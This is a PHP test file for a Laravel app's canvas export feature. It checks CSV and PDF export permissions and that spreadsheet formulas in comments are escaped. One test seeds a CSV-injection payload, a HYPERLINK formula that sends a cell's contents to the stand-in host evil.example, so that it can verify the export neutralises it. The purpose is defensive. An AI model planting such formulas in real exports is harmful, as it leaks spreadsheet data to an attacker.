<?php

namespace Tests\Feature\Canvases;

use App\Domain\Canvases\Actions\ExportCanvasToCsv;
use App\Models\Canvas;
use App\Models\Comment;
use App\Models\CommentThread;
use App\Models\Project;
use App\Models\User;
use App\Models\Workspace;
use App\Models\WorkspaceMember;
use Illuminate\Foundation\Testing\RefreshDatabase;

uses(RefreshDatabase::class);

it('allows workspace reviewers to export csv', function () {
    $user = User::factory()->create();
    $workspace = Workspace::factory()->create();
    $workspace->members()->create([
        'user_id' => $user->id,
        'role' => WorkspaceMember::ROLE_MEMBER,
        'joined_at' => now(),
    ]);

    $project = Project::factory()->create(['workspace_id' => $workspace->id]);
    $canvas = Canvas::factory()->create([
        'workspace_id' => $workspace->id,
        'project_id' => $project->id,
        'title' => 'Test Canvas',
    ]);

    $thread = CommentThread::factory()->create([
        'workspace_id' => $workspace->id,
        'canvas_id' => $canvas->id,
    ]);

    Comment::factory()->create([
        'comment_thread_id' => $thread->id,
        'workspace_id' => $workspace->id,
        'body' => 'Export test comment',
    ]);

    $this->actingAs($user)
        ->getJson(route('canvases.export.csv', $canvas))
        ->assertStatus(200)
        ->assertHeader('Content-Type', 'text/csv; charset=UTF-8')
        ->assertSee('Export test comment');
});

it('denies outsiders from exporting csv', function () {
    $outsider = createOutsider();

    $workspace = Workspace::factory()->create();
    $project = Project::factory()->create(['workspace_id' => $workspace->id]);
    $canvas = Canvas::factory()->create([
        'workspace_id' => $workspace->id,
        'project_id' => $project->id,
    ]);

    $this->actingAs($outsider)
        ->getJson(route('canvases.export.csv', $canvas))
        ->assertStatus(403);
});

it('allows workspace reviewers to export pdf', function () {
    $user = User::factory()->create();
    $workspace = Workspace::factory()->create();
    $workspace->members()->create([
        'user_id' => $user->id,
        'role' => WorkspaceMember::ROLE_MEMBER,
        'joined_at' => now(),
    ]);

    $project = Project::factory()->create(['workspace_id' => $workspace->id]);
    $canvas = Canvas::factory()->create([
        'workspace_id' => $workspace->id,
        'project_id' => $project->id,
        'title' => 'Test Canvas PDF',
    ]);

    $thread = CommentThread::factory()->create([
        'workspace_id' => $workspace->id,
        'canvas_id' => $canvas->id,
    ]);

    Comment::factory()->create([
        'comment_thread_id' => $thread->id,
        'workspace_id' => $workspace->id,
        'body' => 'PDF export comment',
    ]);

    $response = $this->actingAs($user)
        ->getJson(route('canvases.export.pdf', $canvas));

    $response->assertStatus(200);
    // dompdf sets content type application/pdf
    $response->assertHeader('Content-Type', 'application/pdf');
});

it('neutralises spreadsheet formulas reviewers type into comments', function () {
    [$workspace, , $canvas, , $owner] = createCommentableCanvas();
    $thread = CommentThread::factory()->create(['workspace_id' => $workspace->id, 'canvas_id' => $canvas->id, 'project_id' => $canvas->project_id]);
    Comment::factory()->create([
        'comment_thread_id' => $thread->id,
        'workspace_id' => $workspace->id,
        'body' => '=HYPERLINK("https://evil.example/?"&A1,"Click")',
    ]);

    $csv = $this->actingAs($owner)->get(route('canvases.export.csv', $canvas))->assertOk()->getContent();

    expect($csv)->toContain("'=HYPERLINK")
        ->and(ExportCanvasToCsv::cell('+1'))->toBe("'+1")
        ->and(ExportCanvasToCsv::cell('@SUM(A1)'))->toBe("'@SUM(A1)")
        ->and(ExportCanvasToCsv::cell('-2'))->toBe("'-2")
        ->and(ExportCanvasToCsv::cell('Plain text'))->toBe('Plain text');
});
